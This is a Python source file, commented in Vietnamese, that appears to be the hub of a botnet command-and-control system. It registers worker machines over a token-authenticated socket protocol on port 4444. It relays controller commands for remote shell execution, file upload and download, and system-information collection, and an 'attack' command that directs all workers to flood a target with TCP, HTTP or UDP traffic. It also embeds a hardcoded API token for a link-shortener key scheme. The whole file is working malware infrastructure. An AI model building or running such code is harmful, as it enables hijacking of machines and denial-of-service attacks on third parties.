#!/usr/bin/env python3
import socket
import threading
import time
import json
import struct
import traceback
import os
import random
import string
import requests
from typing import Dict, Tuple

HOST = "0.0.0.0"
PORT = int(os.getenv("HUB_PORT", "4444"))

# Token phải giống nhau giữa hub, worker, controller
AUTH_TOKEN = os.getenv("HUB_TOKEN", "CHANGE_ME")

# API token và URL của Link4m
LINK4M_API_TOKEN = "68a96e2c2fc45c60e603c66b"
LINK4M_API_URL = "https://link4m.co/api-shorten/v2"

TYPE_WORKER = "worker"
TYPE_CONTROLLER = "controller"

workers: Dict[int, Dict] = {}
controllers = set()
cid_counter = 0
lock = threading.Lock()
notifications_enabled = True  # Enable join/leave notifications by default


def send_msg(sock: socket.socket, obj: dict):
    data = json.dumps(obj).encode("utf-8")
    sock.sendall(struct.pack("!I", len(data)) + data)


def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("peer disconnected")
        buf += chunk
    return buf


def recv_msg(sock: socket.socket) -> dict:
    header = recv_exact(sock, 4)
    (length,) = struct.unpack("!I", header)
    payload = recv_exact(sock, length)
    return json.loads(payload.decode("utf-8"))


def safe_close(sock: socket.socket):
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except Exception:
        pass
    try:
        sock.close()
    except Exception:
        pass


def now() -> float:
    return time.time()


def broadcast_to_controllers(obj: dict):
    global notifications_enabled
    # Suppress join/leave notifications if notifications are disabled
    if obj.get("type") == "event" and obj.get("event") in ("worker_join", "worker_leave") and not notifications_enabled:
        return

    dead = []
    with lock:
        for c in controllers:
            try:
                send_msg(c, obj)
            except Exception:
                dead.append(c)
        for d in dead:
            controllers.discard(d)


def generate_random_key() -> str:
    # Lấy 5 chữ cái (chữ hoa và chữ thường)
    letters = ''.join(random.choices(string.ascii_letters, k=5))
    # Lấy 5 số
    digits = ''.join(random.choices(string.digits, k=5))
    # Lấy 5 ký tự đặc biệt từ danh sách cho sẵn
    special_characters = "!@#$%^&*()-_=+[]{};:,.<>?/"
    specials = ''.join(random.choices(special_characters, k=5))
    # Ghép với tiền tố "key="
    return f"key={letters}{digits}{specials}"


def get_shortened_link(original_url: str) -> str:
    """
    Sử dụng API của Link4m để rút gọn URL.
    """
    params = {
        "api": LINK4M_API_TOKEN,
        "url": original_url
    }
    try:
        response = requests.get(LINK4M_API_URL, params=params, timeout=10)
        if response.status_code == 200:
            data = response.json()
            # Giả sử API trả về trường 'shortenedUrl'
            if 'shortenedUrl' in data:
                return data['shortenedUrl']
            else:
                return original_url
        else:
            return original_url
    except Exception as e:
        print(f"Lỗi khi rút gọn URL: {e}")
        return original_url


def handle_worker(cid: int, conn: socket.socket, addr: Tuple[str, int], meta: dict):
    global workers
    try:
        with lock:
            workers[cid] = {
                "conn": conn,
                "addr": addr,
                "name": meta.get("name", f"worker-{cid}"),
                "platform": meta.get("platform", "?"),
                "cwd": meta.get("cwd", ""),
                "last_seen": now(),
            }
        broadcast_to_controllers({"type": "event", "event": "worker_join", "cid": cid, "addr": addr[0]})

        while True:
            msg = recv_msg(conn)
            mtype = msg.get("type")
            if mtype == "heartbeat":
                with lock:
                    if cid in workers:
                        workers[cid]["last_seen"] = now()
            elif mtype == "sysinfo":
                broadcast_to_controllers({"type": "sysinfo", "cid": cid, "data": msg.get("data")})
            elif mtype == "exec_result":
                broadcast_to_controllers({
                    "type": "exec_result",
                    "cid": cid,
                    "ok": msg.get("ok", True),
                    "rc": msg.get("rc", 0),
                    "stdout": msg.get("stdout", ""),
                    "stderr": msg.get("stderr", "")
                })
            elif mtype in ("file_chunk", "file_done"):
                broadcast_to_controllers(msg)
            else:
                broadcast_to_controllers({"type": "raw_from_worker", "cid": cid, "msg": msg})
    except Exception:
        traceback.print_exc()
    finally:
        with lock:
            if cid in workers:
                del workers[cid]
        safe_close(conn)
        broadcast_to_controllers({"type": "event", "event": "worker_leave", "cid": cid, "addr": addr[0]})


def handle_controller(conn: socket.socket, addr: Tuple[str, int]):
    global cid_counter, notifications_enabled
    selected_cid = None
    try:
        controllers.add(conn)
        send_msg(conn, {"type": "hello", "msg": "controller_connected",
                        "commands": ["list", "select <id>", "exec <cmd>", "cd <path>",
                                     "broadcast <cmd>", "sysinfo", "upload <local> <remote>",
                                     "download <remote> <local>", "exit <id>",
                                     "attack <ip:port> <ATTACK MODE (tcp/http/udp)> <time> <THREAD>",
                                     "getkey", "quit"]})
        while True:
            req = recv_msg(conn)
            if req.get("type") != "controller_cmd":
                continue
            action = req.get("action", "")
            if action == "list":
                with lock:
                    data = []
                    for cid_val, info in workers.items():
                        data.append({
                            "cid": cid_val,
                            "ip": info["addr"][0],
                            "name": info["name"],
                            "platform": info["platform"],
                            "cwd": info["cwd"],
                            "last_seen": info["last_seen"],
                        })
                    # Nếu không có worker nào, reset cid_counter và tắt thông báo join/leave
                    if not data:
                        cid_counter = 0  # Reset counter so that the next worker gets ID 1
                        notifications_enabled = False
                send_msg(conn, {"type": "list", "workers": data})

            elif action == "select":
                selected_cid = int(req.get("cid"))
                send_msg(conn, {"type": "selected", "cid": selected_cid})

            elif action == "getkey":
                # Tạo key ngẫu nhiên
                key_val = generate_random_key()
                # Tạo URL gốc sử dụng key vừa tạo
                original_url = f"https://getkeycopyrightdung.blogspot.com/2025/08/webkey.html?ma={key_val}"
                # Gọi API rút gọn URL của Link4m
                shortened_url = get_shortened_link(original_url)
                # Lưu thông tin key vào file key.json
                key_info = {
                    "key": key_val,
                    "original_url": original_url,
                    "shortened_url": shortened_url,
                    "generated_at": time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime())
                }
                try:
                    with open("key.json", "w") as f:
                        json.dump(key_info, f, indent=4)
                except Exception as e:
                    send_msg(conn, {"type": "getkey_result", "msg": f"Error saving key: {e}"})
                    continue
                send_msg(conn, {"type": "getkey_result", "msg": f"Link Để Vượt Key Là : {shortened_url}"})

            elif action == "sysinfo":
                with lock:
                    targets = list(workers.keys()) if req.get("broadcast") else [selected_cid]
                for cid_val in targets:
                    if cid_val is None:
                        continue
                    w = workers.get(cid_val)
                    if not w:
                        continue
                    send_msg(w["conn"], {"type": "sysinfo"})

            elif action == "exec":
                cmd = req.get("cmd", "")
                if not cmd:
                    continue
                targets = list(workers.keys()) if req.get("broadcast") else [selected_cid]
                for cid_val in targets:
                    if cid_val is None:
                        continue
                    w = workers.get(cid_val)
                    if not w:
                        continue
                    send_msg(w["conn"], {"type": "exec", "cmd": cmd})

            elif action == "cd":
                path = req.get("path", "")
                w = workers.get(selected_cid or -1)
                if not w:
                    send_msg(conn, {"type": "error", "msg": "no worker selected"})
                    continue
                send_msg(w["conn"], {"type": "cd", "path": path})

            elif action in ("upload", "forward_chunk", "forward_done", "download"):
                w = workers.get(selected_cid or -1)
                if not w:
                    send_msg(conn, {"type": "error", "msg": "no worker selected"})
                    continue
                send_msg(w["conn"], req if action != "upload" else
                         {"type": "file_begin", "direction": "upload",
                          "session_id": req.get("session_id"), "remote_path": req.get("remote_path")})

            elif action == "exit_worker":
                cid_val = int(req.get("cid"))
                w = workers.get(cid_val)
                if w:
                    try:
                        send_msg(w["conn"], {"type": "exit"})
                    except Exception:
                        pass

            elif action == "attack":
                with lock:
                    for cid_val, w in workers.items():
                        try:
                            send_msg(w["conn"], {
                                "type": "attack",
                                "target": req.get("target"),
                                "mode": req.get("mode"),
                                "duration": req.get("duration"),
                                "threads": req.get("threads")
                            })
                        except Exception:
                            pass

            elif action == "quit":
                with lock:
                    for cid_val, w in list(workers.items()):
                        try:
                            send_msg(w["conn"], {"type": "exit"})
                        except Exception:
                            pass
                send_msg(conn, {"type": "bye"})
                break
    except Exception:
        pass
    finally:
        controllers.discard(conn)
        safe_close(conn)


def handle_client(conn: socket.socket, addr: Tuple[str, int]):
    try:
        hello = recv_msg(conn)
        if hello.get("type") != "hello" or hello.get("token") != AUTH_TOKEN:
            send_msg(conn, {"type": "error", "msg": "auth_failed"})
            safe_close(conn)
            return
        role = hello.get("role")
        if role == TYPE_WORKER:
            meta = hello.get("meta", {})
            global cid_counter
            with lock:
                cid_counter += 1
                cid = cid_counter
            send_msg(conn, {"type": "hello_ack", "cid": cid})
            handle_worker(cid, conn, addr, meta)
        elif role == TYPE_CONTROLLER:
            send_msg(conn, {"type": "hello_ack", "role": "controller"})
            handle_controller(conn, addr)
        else:
            send_msg(conn, {"type": "error", "msg": "unknown_role"})
    except Exception:
        safe_close(conn)


def accept_loop():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(128)
    print(f"[HUB] Listening on {HOST}:{PORT}")
    try:
        while True:
            conn, addr = server.accept()
            threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()
    finally:
        server.close()


if __name__ == "__main__":
    accept_loop()